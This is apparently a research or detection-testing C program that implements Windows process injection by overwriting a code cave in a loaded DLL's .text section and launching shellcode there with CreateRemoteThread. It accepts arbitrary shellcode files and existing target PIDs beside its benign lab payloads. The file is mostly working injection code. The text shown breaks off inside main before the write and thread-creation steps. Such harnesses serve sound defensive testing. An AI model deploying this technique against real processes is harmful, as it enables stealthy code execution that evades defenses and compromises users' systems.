/*
 * Technique 18: DLL .text overwrite (image-backed code cave)
 *
 *   OpenProcess(PROCESS_CREATE_THREAD | PROCESS_VM_OPERATION | PROCESS_VM_WRITE |
 *               PROCESS_VM_READ | PROCESS_QUERY_INFORMATION | SYNCHRONIZE)
 *   Enumerate target modules -> verify chosen host DLL (--dll, default version.dll)
 *   ReadProcessMemory(PE headers) -> locate executable .text section
 *   Scan .text for a safe code cave: trailing alignment slack after VirtualSize,
 *     or an interior run of 0xCC/0x00 alignment padding (or explicit --text-offset)
 *   ReadProcessMemory original bytes (backup)
 *   VirtualProtectEx(text page, RW) -> WriteProcessMemory(shellcode)
 *     -> VirtualProtectEx(original RX protection)
 *   CreateRemoteThread at the shellcode inside the MEM_IMAGE .text page
 *   Verify the remote thread start address is inside the host module image
 *   Wait for thread completion, then restore original bytes/protection (read-back)
 *
 * No new executable private memory is allocated: the remote thread start address
 * resolves inside an already-loaded legitimate DLL's image-backed .text. The lab
 * victim (--victim-mode dll) explicitly loads the host DLL and sleeps so that
 * precondition exists.
 *
 * Test harness options:
 *   --pid <pid>           inject into an existing process instead of spawning a victim
 *   --payload <name>      embedded payload: print_message (default), create_temp_file, exit_error
 *   --shellcode <file>    inject raw shellcode from a file instead of an embedded payload
 *   --victim-wait <ms>    lifetime of the self-spawned victim process (default 20000)
 *   --timeout <ms>        wait for the remote thread (default 5000)
 *   --dll <name>          host DLL the victim loads / injector overwrites (default version.dll)
 *   --text-offset <n>     optional offset into .text (decimal or 0x hex); overrides the
 *                         automatic safe code-cave selection
 *   --victim-mode <mode>  victim mode for --victim or spawned victim: dll (default)
 *   --keep-victim         leave a spawned victim running after the test
 *   --victim              internal mode: load --dll, sleep for --victim-wait, exit
 */

#define _WIN32_WINNT 0x0601

#include <windows.h>
#include <tlhelp32.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <wchar.h>
#include <stdint.h>
#include <stddef.h>

#include "embedded_shellcodes.h"

#define DEFAULT_VICTIM_WAIT_MS 20000
#define DEFAULT_TIMEOUT_MS      5000
#define SETTLE_MS               150
#define POLL_MS                 10
#define MODULE_WAIT_MS          3000
#define MAX_SECTIONS            128

#define DEFAULT_HOST_DLL L"version.dll"

typedef struct {
    const char    *name;
    const BYTE    *data;
    DWORD          size;
} Payload;

static const Payload EMBEDDED_PAYLOADS[] = {
    { "print_message",    embed_print_message,    embed_print_message_len    },
    { "create_temp_file", embed_create_temp_file, embed_create_temp_file_len },
    { "exit_error",       embed_exit_error,       embed_exit_error_len       },
};

typedef struct {
    uint64_t base;
    uint64_t size;
    WCHAR    path[MAX_PATH];
} ModuleInfo;

typedef struct {
    uint64_t text_rva;
    uint64_t text_vsize;
    uint64_t text_raw_size;
    uint64_t text_limit_rva;
    uint64_t section_align;
    uint64_t entry_rva;
    DWORD    characteristics;
} HostTextInfo;

static const char *g_prog = "app.exe";

static void usage(void)
{
    fprintf(stderr,
        "usage: %s [--pid PID] [--payload print_message|create_temp_file|exit_error]\n"
        "       %*s [--shellcode FILE] [--victim-wait MS] [--timeout MS]\n"
        "       %*s [--dll NAME] [--text-offset OFFSET] [--victim-mode dll]\n"
        "       %*s [--keep-victim] [--victim]\n"
        "\n"
        "mechanism:\n"
        "  DLL .text overwrite with an image-backed code cave. Locates a loaded\n"
        "  host DLL in the target, parses its in-memory PE headers, scans the\n"
        "  executable .text section for a safe code cave (trailing alignment slack\n"
        "  after VirtualSize, an interior 0xCC/0x00 padding run, or --text-offset),\n"
        "  backs up the original bytes, temporarily makes the page writable (RW,\n"
        "  never RWX), writes shellcode, restores RX protection, and executes it\n"
        "  with CreateRemoteThread from image-backed memory. It verifies the thread\n"
        "  start lies in the host MEM_IMAGE .text, then restores the original bytes\n"
        "  and protection after execution.\n"
        "preconditions:\n"
        "  Same-user x64 running process that already has the chosen host DLL\n"
        "  (--dll, default version.dll) loaded with a safe .text patch region of\n"
        "  at least payload size (trailing alignment slack, a padding cave, or a\n"
        "  safe --text-offset region in executable MEM_IMAGE pages). The DLL must\n"
        "  not execute the overwritten bytes while patched; active code paths and\n"
        "  DllMain/entry point must be avoided. Access rights:\n"
        "  PROCESS_CREATE_THREAD | PROCESS_VM_OPERATION | PROCESS_VM_WRITE |\n"
        "  PROCESS_VM_READ | PROCESS_QUERY_INFORMATION | SYNCHRONIZE.\n"
        "  Tested Windows 11 23H2 (build 22631): version.dll .text has 0x5b0\n"
        "  bytes of trailing slack (enough for the largest embedded payload).\n"
        "  The lab victim (--victim --victim-mode dll) loads --dll then sleeps;\n"
        "  that loaded DLL is purely a test precondition. A real target must\n"
        "  already have a suitable host DLL loaded; --pid does not load one.\n"
        "payloads:\n"
        "  print_message (default)  MutaGen-ICE on inherited stdout for a spawned\n"
        "                           victim (no programmatic check for --pid)\n"
        "  create_temp_file         %%TEMP%%\\<target pid>.txt\n"
        "  exit_error               target exits with code 42 (self-spawned victims\n"
        "                           only; refused for --pid)\n"
        "  --shellcode FILE         arbitrary returning raw shellcode\n",
        g_prog, (int)strlen(g_prog), "",
        (int)strlen(g_prog), "",
        (int)strlen(g_prog), "");
}

/* Duplicate a standard handle so it can be inherited by the victim process.
 * This lets injected shellcode that writes to STD_OUTPUT_HANDLE appear in our
 * own captured stdout. */
static HANDLE duplicate_inheritable(HANDLE h)
{
    HANDLE dup = NULL;
    if (h == NULL || h == INVALID_HANDLE_VALUE) {
        return NULL;
    }
    if (!DuplicateHandle(GetCurrentProcess(), h, GetCurrentProcess(),
                         &dup, 0, TRUE, DUPLICATE_SAME_ACCESS)) {
        return NULL;
    }
    return dup;
}

static BOOL spawn_victim(DWORD wait_ms, const WCHAR *dll_name, PROCESS_INFORMATION *pi)
{
    WCHAR exe[MAX_PATH];
    WCHAR cmdline[1024];
    STARTUPINFOW si;
    HANDLE h_in  = NULL;
    HANDLE h_out = NULL;
    HANDLE h_err = NULL;
    BOOL use_std = FALSE;
    BOOL ok;

    if (GetModuleFileNameW(NULL, exe, MAX_PATH) == 0) {
        fprintf(stderr, "[-] GetModuleFileNameW failed (error %lu)\n", GetLastError());
        return FALSE;
    }

    if (swprintf(cmdline, sizeof(cmdline) / sizeof(cmdline[0]),
                 L"\"%ls\" --victim --victim-mode dll --dll \"%ls\" --victim-wait %lu",
                 exe, dll_name, (unsigned long)wait_ms) < 0) {
        fprintf(stderr, "[-] victim command line too long\n");
        return FALSE;
    }

    h_in  = duplicate_inheritable(GetStdHandle(STD_INPUT_HANDLE));
    h_out = duplicate_inheritable(GetStdHandle(STD_OUTPUT_HANDLE));
    h_err = duplicate_inheritable(GetStdHandle(STD_ERROR_HANDLE));
    if (h_in != NULL && h_out != NULL && h_err != NULL) {
        use_std = TRUE;
    }

    ZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    if (use_std) {
        si.dwFlags    = STARTF_USESTDHANDLES;
        si.hStdInput  = h_in;
        si.hStdOutput = h_out;
        si.hStdError  = h_err;
    }

    ZeroMemory(pi, sizeof(*pi));
    ok = CreateProcessW(exe, cmdline, NULL, NULL, TRUE, 0, NULL, NULL, &si, pi);
    if (!ok) {
        fprintf(stderr, "[-] CreateProcessW failed (error %lu)\n", GetLastError());
    }

    if (h_in)  CloseHandle(h_in);
    if (h_out) CloseHandle(h_out);
    if (h_err) CloseHandle(h_err);

    return ok;
}

static int run_victim(DWORD wait_ms, const WCHAR *dll_name)
{
    HMODULE h_dll;
    HANDLE h_ready = NULL;
    WCHAR ready_name[64];
    ULONGLONG start;

    h_dll = LoadLibraryW(dll_name);
    if (!h_dll) {
        fprintf(stderr, "[-] victim LoadLibraryW(%ls) failed (error %lu)\n",
                dll_name, GetLastError());
        return 1;
    }
    printf("[*] victim mode=dll: loaded host DLL %ls at %p\n",
           dll_name, (void *)h_dll);
    fflush(stdout);

    /* Signal a per-PID event after LoadLibrary has fully returned so the
     * injector does not patch .text while the loader is still initializing
     * the host DLL. */
    swprintf(ready_name, sizeof(ready_name) / sizeof(ready_name[0]),
             L"Local\\procinj18-ready-%lu", (unsigned long)GetCurrentProcessId());
    h_ready = CreateEventW(NULL, TRUE, TRUE, ready_name);

    start = GetTickCount64();
    for (;;) {
        ULONGLONG elapsed = GetTickCount64() - start;
        if (wait_ms != 0 && elapsed >= (ULONGLONG)wait_ms) {
            break;
        }
        if (wait_ms != 0 && (ULONGLONG)wait_ms - elapsed < 50) {
            Sleep((DWORD)((ULONGLONG)wait_ms - elapsed));
        } else {
            Sleep(50);
        }
    }
    if (h_ready) {
        CloseHandle(h_ready);
    }
    return 0;
}

static BYTE *read_file(const char *path, DWORD *size_out)
{
    FILE *f;
    long len;
    BYTE *buf;

    f = fopen(path, "rb");
    if (!f) {
        fprintf(stderr, "[-] cannot open shellcode file '%s'\n", path);
        return NULL;
    }
    if (fseek(f, 0, SEEK_END) != 0) {
        fclose(f);
        fprintf(stderr, "[-] fseek failed on '%s'\n", path);
        return NULL;
    }
    len = ftell(f);
    if (len <= 0) {
        fclose(f);
        fprintf(stderr, "[-] shellcode file '%s' is empty or unreadable\n", path);
        return NULL;
    }
    rewind(f);
    buf = (BYTE *)malloc((size_t)len);
    if (!buf) {
        fclose(f);
        fprintf(stderr, "[-] out of memory reading '%s'\n", path);
        return NULL;
    }
    if (fread(buf, 1, (size_t)len, f) != (size_t)len) {
        fclose(f);
        free(buf);
        fprintf(stderr, "[-] short read on '%s'\n", path);
        return NULL;
    }
    fclose(f);
    *size_out = (DWORD)len;
    return buf;
}

static const WCHAR *wcs_basename(const WCHAR *path)
{
    const WCHAR *b1 = wcsrchr(path, L'\\');
    const WCHAR *b2 = wcsrchr(path, L'/');
    const WCHAR *base = path;
    if (b1 && b1 + 1 > base) {
        base = b1 + 1;
    }
    if (b2 && b2 + 1 > base) {
        base = b2 + 1;
    }
    return base;
}

static int find_module(DWORD pid, const WCHAR *dll_name, ModuleInfo *out)
{
    HANDLE snap;
    MODULEENTRY32W me;
    const WCHAR *want = wcs_basename(dll_name);
    int found = 0;

    if (out) {
        ZeroMemory(out, sizeof(*out));
    }
    snap = CreateToolhelp32Snapshot(TH32CS_SNAPMODULE | TH32CS_SNAPMODULE32, pid);
    if (snap == INVALID_HANDLE_VALUE) {
        return 0;
    }
    me.dwSize = sizeof(me);
    if (Module32FirstW(snap, &me)) {
        do {
            if (_wcsicmp(me.szModule, want) == 0) {
                if (out) {
                    out->base = (uint64_t)(uintptr_t)me.modBaseAddr;
                    out->size = (uint64_t)me.modBaseSize;
                    wcsncpy(out->path, me.szExePath, MAX_PATH - 1);
                    out->path[MAX_PATH - 1] = 0;
                }
                found = 1;
                break;
            }
        } while (Module32NextW(snap, &me));
    }
    CloseHandle(snap);
    return found;
}

static int wait_for_victim_ready(DWORD pid, HANDLE h_watch, DWORD wait_ms)
{
    WCHAR ready_name[64];
    ULONGLONG start = GetTickCount64();

    swprintf(ready_name, sizeof(ready_name) / sizeof(ready_name[0]),
             L"Local\\procinj18-ready-%lu", (unsigned long)pid);
    for (;;) {
        HANDLE h_ready = OpenEventW(SYNCHRONIZE, FALSE, ready_name);
        if (h_ready) {
            DWORD r = WaitForSingleObject(h_ready, wait_ms);
            CloseHandle(h_ready);
            return r == WAIT_OBJECT_0;
        }
        if (h_watch && WaitForSingleObject(h_watch, 0) == WAIT_OBJECT_0) {
            return 0;
        }
        if ((DWORD)(GetTickCount64() - start) >= wait_ms) {
            return 0;
        }
        Sleep(POLL_MS);
    }
}

static int wait_for_module(DWORD pid, HANDLE h_watch, const WCHAR *dll_name,
                           ModuleInfo *out, DWORD wait_ms)
{
    ULONGLONG start = GetTickCount64();
    for (;;) {
        if (find_module(pid, dll_name, out)) {
            return 1;
        }
        if (h_watch && WaitForSingleObject(h_watch, 0) == WAIT_OBJECT_0) {
            return 0;
        }
        if ((DWORD)(GetTickCount64() - start) >= wait_ms) {
            return 0;
        }
        Sleep(POLL_MS);
    }
}

static int read_remote(HANDLE h_proc, uint64_t addr, void *buf, SIZE_T size)
{
    SIZE_T got = 0;
    if (!ReadProcessMemory(h_proc, (LPCVOID)(uintptr_t)addr, buf, size, &got) ||
        got != size) {
        return 0;
    }
    return 1;
}

static int write_remote(HANDLE h_proc, uint64_t addr, const void *buf, SIZE_T size)
{
    SIZE_T put = 0;
    if (!WriteProcessMemory(h_proc, (LPVOID)(uintptr_t)addr, buf, size, &put) ||
        put != size) {
        return 0;
    }
    return 1;
}

static uint64_t align_up_u64(uint64_t value, uint64_t align)
{
    if (align <= 1) {
        return value;
    }
    return (value + align - 1) & ~(align - 1);
}

static int parse_remote_text(HANDLE h_proc, uint64_t base, HostTextInfo *out)
{
    IMAGE_DOS_HEADER dos;
    IMAGE_NT_HEADERS64 nt;
    IMAGE_SECTION_HEADER secs[MAX_SECTIONS];
    uint64_t sec_table;
    uint64_t next_rva = 0;
    uint64_t aligned_end;
    uint64_t limit;
    uint64_t sec_align;
    int found = 0;
    int i;

    ZeroMemory(out, sizeof(*out));

    if (!read_remote(h_proc, base, &dos, sizeof(dos))) {
        fprintf(stderr, "[-] ReadProcessMemory(DOS header) failed at 0x%llx (error %lu)\n",
                (unsigned long long)base, GetLastError());
        return 0;
    }
    if (dos.e_magic != IMAGE_DOS_SIGNATURE || dos.e_lfanew <= 0 ||
        dos.e_lfanew > 0x10000) {
        fprintf(stderr, "[-] invalid DOS header in target module @ 0x%llx\n",
                (unsigned long long)base);
        return 0;
    }
    if (!read_remote(h_proc, base + (uint64_t)dos.e_lfanew, &nt, sizeof(nt))) {
        fprintf(stderr, "[-] ReadProcessMemory(NT headers) failed (error %lu)\n",
                GetLastError());
        return 0;
    }
    if (nt.Signature != IMAGE_NT_SIGNATURE ||
        nt.FileHeader.Machine != IMAGE_FILE_MACHINE_AMD64 ||
        nt.OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC) {
        fprintf(stderr, "[-] target module is not an x64 PE image\n");
        return 0;
    }
    if (nt.FileHeader.NumberOfSections == 0 ||
        nt.FileHeader.NumberOfSections > MAX_SECTIONS) {
        fprintf(stderr, "[-] unsupported PE section count %u\n",
                (unsigned)nt.FileHeader.NumberOfSections);
        return 0;
    }

    sec_table = base + (uint64_t)dos.e_lfanew + sizeof(DWORD) +
                sizeof(IMAGE_FILE_HEADER) +
                (uint64_t)nt.FileHeader.SizeOfOptionalHeader;
    if (!read_remote(h_proc, sec_table, secs,
                     (SIZE_T)nt.FileHeader.NumberOfSections * sizeof(secs[0]))) {
        fprintf(stderr, "[-] ReadProcessMemory(section table) failed (error %lu)\n",
                GetLastError());
        return 0;
    }

    for (i = 0; i < (int)nt.FileHeader.NumberOfSections; i++) {
        if (strncmp((const char *)secs[i].Name, ".text", 5) == 0) {
            uint64_t vsize = secs[i].Misc.VirtualSize;
            if (vsize == 0) {
                vsize = secs[i].SizeOfRawData;
            }
            out->text_rva = secs[i].VirtualAddress;
            out->text_vsize = vsize;
            out->text_raw_size = secs[i].SizeOfRawData;
            out->characteristics = secs[i].Characteristics;
            found = 1;
            break;
        }
    }
    if (!found || out->text_vsize == 0) {
        fprintf(stderr, "[-] host module has no usable .text section\n");
        return 0;
    }
    if ((out->characteristics & IMAGE_SCN_MEM_EXECUTE) == 0) {
        fprintf(stderr, "[-] host module .text section is not executable "
                        "(characteristics=0x%lx)\n",
                (unsigned long)out->characteristics);
        return 0;
    }

    sec_align = nt.OptionalHeader.SectionAlignment;
    if (sec_align < 0x1000) {
        sec_align = 0x1000;
    }
    out->section_align = sec_align;
    out->entry_rva = nt.OptionalHeader.AddressOfEntryPoint;

    for (i = 0; i < (int)nt.FileHeader.NumberOfSections; i++) {
        uint64_t rva = secs[i].VirtualAddress;
        if (rva > out->text_rva && (next_rva == 0 || rva < next_rva)) {
            next_rva = rva;
        }
    }
    aligned_end = align_up_u64(out->text_rva + out->text_vsize, sec_align);
    limit = aligned_end;
    if (next_rva != 0 && next_rva < limit) {
        limit = next_rva;
    }
    if (limit < out->text_rva + out->text_vsize) {
        fprintf(stderr, "[-] invalid PE layout: next section overlaps .text\n");
        return 0;
    }
    out->text_limit_rva = limit;
    return 1;
}

/* Find the longest run of `pad_byte` in .text that can hold `needed` bytes
 * without overlapping the PE entry point. Returns the run start RVA or 0. */
static uint64_t find_padding_run(const BYTE *text, uint64_t text_size,
                                 uint64_t text_rva, uint64_t entry_rva,
                                 BYTE pad_byte, uint64_t needed)
{
    uint64_t best_start = 0;
    uint64_t best_len = 0;
    uint64_t run_start = 0;
    uint64_t run_len = 0;
    uint64_t i;

    for (i = 0; i <= text_size; i++) {
        int is_pad = (i < text_size && text[i] == pad_byte);
        if (is_pad) {
            if (run_len == 0) {
                run_start = i;
            }
            run_len++;
        } else {
            if (run_len >= needed) {
                uint64_t rva = text_rva + run_start;
                uint64_t run_end_rva = rva + run_len;
                int overlaps_entry = (entry_rva >= rva &&
                                      entry_rva < run_end_rva);
                if (!overlaps_entry && run_len > best_len) {
                    best_start = rva;
                    best_len = run_len;
                }
            }
            run_len = 0;
        }
    }
    if (best_len == 0) {
        return 0;
    }
    /* 16-byte align the cave start inside the run when possible. */
    {
        uint64_t aligned = align_up_u64(best_start, 16);
        uint64_t run_end = best_start + best_len;
        if (aligned < best_start || aligned + needed > run_end) {
            return best_start;
        }
        return aligned;
    }
}

/* Scan .text for a safe image-backed code cave:
 *   1. trailing alignment slack after .text VirtualSize (preferred),
 *   2. interior 0xCC (INT3) padding run,
 *   3. interior 0x00 padding run.
 * Returns 1 and sets cave_rva/source on success. */
static int find_safe_text_cave(HANDLE h_proc, uint64_t module_base,
                               const HostTextInfo *text, DWORD payload_size,
                               uint64_t *cave_rva_out, const char **source_out)
{
    uint64_t text_end_rva = text->text_rva + text->text_vsize;
    uint64_t slack = text->text_limit_rva > text_end_rva ?
                     text->text_limit_rva - text_end_rva : 0;
    BYTE *buf = NULL;
    uint64_t found;

    if (slack >= (uint64_t)payload_size) {
        *cave_rva_out = text_end_rva;
        *source_out = "trailing alignment slack after VirtualSize";
        return 1;
    }
    if (text->text_vsize > 16ULL * 1024 * 1024) {
        fprintf(stderr, "[-] .text section too large to scan (0x%llx bytes)\n",
                (unsigned long long)text->text_vsize);
        return 0;
    }
    buf = (BYTE *)malloc((size_t)text->text_vsize);
    if (!buf) {
        fprintf(stderr, "[-] out of memory scanning .text for a code cave\n");
        return 0;
    }
    if (!read_remote(h_proc, module_base + text->text_rva, buf,
                     (SIZE_T)text->text_vsize)) {
        fprintf(stderr, "[-] ReadProcessMemory(.text scan) failed (error %lu)\n",
                GetLastError());
        free(buf);
        return 0;
    }

    found = find_padding_run(buf, text->text_vsize, text->text_rva,
                             text->entry_rva, 0xCC, payload_size);
    if (found != 0) {
        *cave_rva_out = found;
        *source_out = "interior 0xCC padding code cave";
        free(buf);
        return 1;
    }
    found = find_padding_run(buf, text->text_vsize, text->text_rva,
                             text->entry_rva, 0x00, payload_size);
    if (found != 0) {
        *cave_rva_out = found;
        *source_out = "interior 0x00 padding code cave";
        free(buf);
        return 1;
    }
    free(buf);
    return 0;
}

typedef LONG NTSTATUS;
typedef NTSTATUS (NTAPI *NtQueryInformationThread_fn)(HANDLE, ULONG, PVOID,
                                                      ULONG, PULONG);

/* Query the Win32 start address of a thread (ThreadQuerySetWin32StartAddress=9)
 * so we can independently confirm CreateRemoteThread started in our cave. */
static int query_thread_start_address(HANDLE h_thread, uint64_t *addr_out)
{
    static NtQueryInformationThread_fn fn = NULL;
    static int tried = 0;
    HMODULE ntdll;
    uint64_t start = 0;
    ULONG ret_len = 0;
    NTSTATUS st;

    if (!tried) {
        tried = 1;
        ntdll = GetModuleHandleW(L"ntdll.dll");
        if (ntdll) {
            fn = (NtQueryInformationThread_fn)(void *)GetProcAddress(
                ntdll, "NtQueryInformationThread");
        }
    }
    if (!fn) {
        return 0;
    }
    st = fn(h_thread, 9, &start, (ULONG)sizeof(start), &ret_len);
    if (st < 0 || ret_len < sizeof(start) || start == 0) {
        return 0;
    }
    *addr_out = start;
    return 1;
}

static int validate_exec_image_range(HANDLE h_proc, uint64_t module_base,
                                     uint64_t addr, SIZE_T size)
{
    uint64_t cur = addr;
    uint64_t end = addr + (uint64_t)size;

    if (end < addr) {
        return 0;
    }
    while (cur < end) {
        MEMORY_BASIC_INFORMATION mbi;
        DWORD prot;
        DWORD base_prot;
        uint64_t region_end;

        if (VirtualQueryEx(h_proc, (LPCVOID)(uintptr_t)cur, &mbi,
                           sizeof(mbi)) != sizeof(mbi)) {
            fprintf(stderr, "[-] VirtualQueryEx(0x%llx) failed (error %lu)\n",
                    (unsigned long long)cur, GetLastError());
            return 0;
        }
        if (mbi.State != MEM_COMMIT || mbi.Type != MEM_IMAGE ||
            (uint64_t)(uintptr_t)mbi.AllocationBase != module_base) {
            fprintf(stderr, "[-] target range 0x%llx is not committed MEM_IMAGE "
                            "owned by host module (state=0x%lx type=0x%lx base=0x%llx)\n",
                    (unsigned long long)cur, (unsigned long)mbi.State,
                    (unsigned long)mbi.Type,
                    (unsigned long long)(uintptr_t)mbi.AllocationBase);
            return 0;
        }
        prot = mbi.Protect;
        if (prot & (PAGE_GUARD | PAGE_NOACCESS)) {
            fprintf(stderr, "[-] target range 0x%llx has unusable protection 0x%lx\n",
                    (unsigned long long)cur, (unsigned long)prot);
            return 0;
        }
        base_prot = prot & 0xFF;
        if (base_prot != PAGE_EXECUTE &&
            base_prot != PAGE_EXECUTE_READ &&
            base_prot != PAGE_EXECUTE_READWRITE &&
            base_prot != PAGE_EXECUTE_WRITECOPY) {
            fprintf(stderr, "[-] target range 0x%llx is not executable "
                            "(protect=0x%lx)\n",
                    (unsigned long long)cur, (unsigned long)prot);
            return 0;
        }
        region_end = (uint64_t)(uintptr_t)mbi.BaseAddress + mbi.RegionSize;
        if (region_end <= cur) {
            return 0;
        }
        cur = region_end;
    }
    return 1;
}

static int restore_text_bytes(HANDLE h_proc, uint64_t addr, const BYTE *backup,
                              SIZE_T size, DWORD original_protect)
{
    DWORD old_protect = 0;
    DWORD ignored = 0;
    BYTE *verify = NULL;

    if (!VirtualProtectEx(h_proc, (LPVOID)(uintptr_t)addr, size,
                          PAGE_READWRITE, &old_protect)) {
        fprintf(stderr, "[-] VirtualProtectEx(.text -> RW) failed during restore "
                        "(error %lu)\n", GetLastError());
        return 0;
    }
    if (!write_remote(h_proc, addr, backup, size)) {
        fprintf(stderr, "[-] WriteProcessMemory(.text backup restore) failed "
                        "(error %lu)\n", GetLastError());
        VirtualProtectEx(h_proc, (LPVOID)(uintptr_t)addr, size,
                         original_protect, &ignored);
        return 0;
    }
    if (!VirtualProtectEx(h_proc, (LPVOID)(uintptr_t)addr, size,
                          original_protect, &ignored)) {
        fprintf(stderr, "[-] VirtualProtectEx(restore .text protection 0x%lx) "
                        "failed (error %lu)\n",
                (unsigned long)original_protect, GetLastError());
        return 0;
    }

    verify = (BYTE *)malloc(size);
    if (!verify) {
        fprintf(stderr, "[-] out of memory verifying restored bytes\n");
        return 0;
    }
    if (!read_remote(h_proc, addr, verify, size) ||
        memcmp(verify, backup, size) != 0) {
        fprintf(stderr, "[-] restored .text bytes failed read-back verification\n");
        free(verify);
        return 0;
    }
    free(verify);
    return 1;
}

int main(int argc, char **argv)
{
    DWORD target_pid = 0;
    DWORD victim_wait = DEFAULT_VICTIM_WAIT_MS;
    DWORD timeout_ms = DEFAULT_TIMEOUT_MS;
    const char *payload_name = "print_message";
    const char *shellcode_path = NULL;
    const char *victim_mode_name = "dll";
    const WCHAR *host_dll = DEFAULT_HOST_DLL;
    int host_dll_owned = 0;
    int keep_victim = 0;
    int victim_mode = 0;
    int has_text_offset = 0;
    DWORD text_offset = 0;

    const BYTE *sc = NULL;
    DWORD sc_size = 0;
    const char *sc_source = NULL;
    int sc_owned = 0;
    const char *result_check = NULL;

    PROCESS_INFORMATION pi;
    BOOL spawned = FALSE;
    HANDLE h_proc = NULL;
    HANDLE h_thread = NULL;
    DWORD tid = 0;
    ModuleInfo mod;
    HostTextInfo text;
    uint64_t cave_rva = 0;
    uint64_t cave_addr = 0;
    uint64_t text_end_rva = 0;
    const char *cave_source = NULL;
    DWORD original_protect = 0;
    BYTE *backup = NULL;
    int patched = 0;
    int thread_running = 0;
    int leave_stomped = 0;
    int start_check_failed = 0;
    int process_exited = 0;
    DWORD process_code = 0;
    DWORD wait_res;
    DWORD thread_code = 0;
    int rc = 1;
    int i;

    ZeroMemory(&pi, sizeof(pi));
    ZeroMemory(&mod, sizeof(mod));
    ZeroMemory(&text, sizeof(text));

    for (i = 1; i < argc; i++) {
        if (strcmp(argv[i], "--victim") == 0) {
            victim_mode = 1;
        } else if (strcmp(argv[i], "--victim-wait") == 0 && i + 1 < argc) {
            victim_wait = (DWORD)strtoul(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--victim-mode") == 0 && i + 1 < argc) {
            victim_mode_name = argv[++i];
        } else if (strcmp(argv[i], "--pid") == 0 && i + 1 < argc) {
            target_pid = (DWORD)strtoul(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--payload") == 0 && i + 1 < argc) {
            payload_name = argv[++i];
        } else if (strcmp(argv[i], "--shellcode") == 0 && i + 1 < argc) {
            shellcode_path = argv[++i];
        } else if (strcmp(argv[i], "--timeout") == 0 && i + 1 < argc) {
            timeout_ms = (DWORD)strtoul(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--dll") == 0 && i + 1 < argc) {
            const char *name = argv[++i];
            size_t len = strlen(name) + 1;
            WCHAR *wide = (WCHAR *)malloc(len * sizeof(WCHAR));
            if (!wide) {
                fprintf(stderr, "[-] out of memory for --dll\n");
                return 1;
            }
            if (MultiByteToWideChar(CP_ACP, 0, name, -1, wide, (int)len) == 0) {
                fprintf(stderr, "[-] invalid --dll name '%s'\n", name);
                free(wide);
                return 2;
            }
            host_dll = wide;
            host_dll_owned = 1;
        } else if (strcmp(argv[i], "--text-offset") == 0 && i + 1 < argc) {
            char *endp = NULL;
            unsigned long v = strtoul(argv[++i], &endp, 0);
            if (!endp || *endp != '\0') {
                fprintf(stderr, "[-] invalid --text-offset '%s'\n", argv[i]);
                return 2;
            }
            text_offset = (DWORD)v;
            has_text_offset = 1;
        } else if (strcmp(argv[i], "--keep-victim") == 0) {
            keep_victim = 1;
        } else if (strcmp(argv[i], "--help") == 0 || strcmp(argv[i], "-h") == 0) {
            usage();
            return 0;
        } else {
            fprintf(stderr, "[-] unknown or incomplete option: %s\n", argv[i]);
            usage();
            return 2;
        }
    }

    if (victim_mode) {
        if (strcmp(victim_mode_name, "dll") != 0) {
            fprintf(stderr, "[-] unsupported victim mode '%s' (only 'dll' is implemented)\n",
                    victim_mode_name);
            return 2;
        }
        return run_victim(victim_wait, host_dll);
    }

    setvbuf(stdout, NULL, _IONBF, 0);

    if (shellcode_path == NULL && strcmp(payload_name, "exit_error") == 0 &&
        target_pid != 0) {
        fprintf(stderr, "[-] refusing --payload exit_error with --pid: "
                        "exit_error is only allowed on a self-spawned victim\n");
        return 2;
    }

    printf("[*] Technique 18: DLL .text overwrite (image-backed code cave)\n");
    printf("[*] required precondition: target has host DLL %ls loaded with a safe "
           "executable .text region (lab victim --victim-mode dll loads it)\n",
           host_dll);

    /* Resolve the payload. */
    if (shellcode_path != NULL) {
        BYTE *file_buf = read_file(shellcode_path, &sc_size);
        if (!file_buf) {
            return 1;
        }
        sc = file_buf;
        sc_owned = 1;
        sc_source = shellcode_path;
        result_check = NULL;
    } else {
        for (i = 0; i < (int)(sizeof(EMBEDDED_PAYLOADS) / sizeof(EMBEDDED_PAYLOADS[0])); i++) {
            if (strcmp(payload_name, EMBEDDED_PAYLOADS[i].name) == 0) {
                sc = EMBEDDED_PAYLOADS[i].data;
                sc_size = EMBEDDED_PAYLOADS[i].size;
                sc_source = EMBEDDED_PAYLOADS[i].name;
                result_check = EMBEDDED_PAYLOADS[i].name;
                break;
            }
        }
        if (!sc) {
            fprintf(stderr, "[-] unknown embedded payload '%s' "
                            "(try print_message, create_temp_file, exit_error)\n",
                    payload_name);
            return 2;
        }
    }
    if (!sc || sc_size == 0) {
        fprintf(stderr, "[-] no payload resolved\n");
        goto cleanup;
    }
    printf("[+] payload: %s (%lu bytes)\n", sc_source, (unsigned long)sc_size);

    /* Obtain target and ensure the host DLL is loaded. */
    if (target_pid == 0) {
        if (!spawn_victim(victim_wait, host_dll, &pi)) {
            goto cleanup;
        }
        spawned = TRUE;
        target_pid = pi.dwProcessId;
        printf("[+] spawned victim pid=%lu\n", (unsigned long)target_pid);
        printf("[*] lab victim precondition: --victim-mode dll loads %ls and sleeps "
               "(test harness only)\n", host_dll);
        if (!wait_for_victim_ready(target_pid, pi.hProcess, MODULE_WAIT_MS)) {
            fprintf(stderr, "[-] spawned victim did not signal host DLL ready within "
                            "%lu ms\n", (unsigned long)MODULE_WAIT_MS);
            goto cleanup;
        }
        if (!wait_for_module(target_pid, pi.hProcess, host_dll, &mod, MODULE_WAIT_MS)) {
            fprintf(stderr, "[-] host DLL %ls was not loaded by spawned victim within "
                            "%lu ms\n", host_dll, (unsigned long)MODULE_WAIT_MS);
            fprintf(stderr, "[-] precondition missing: victim must be able to load "
                            "the chosen host DLL\n");
            goto cleanup;
        }
    } else {
        printf("[+] target pid: %lu (existing process)\n", (unsigned long)target_pid);
        if (!find_module(target_pid, host_dll, &mod)) {
            fprintf(stderr, "[-] target pid %lu does not have host DLL %ls loaded\n",
                    (unsigned long)target_pid, host_dll);
            fprintf(stderr, "[-] precondition missing: target must already have a "
                            "suitable host DLL loaded\n");
            goto cleanup;
        }
    }
    printf("[+] host module %ls base=0x%llx size=0x%llx path=%ls\n",
           wcs_basename(host_dll),
           (unsigned long long)mod.base,
           (unsigned long long)mod.size,
           mod.path);

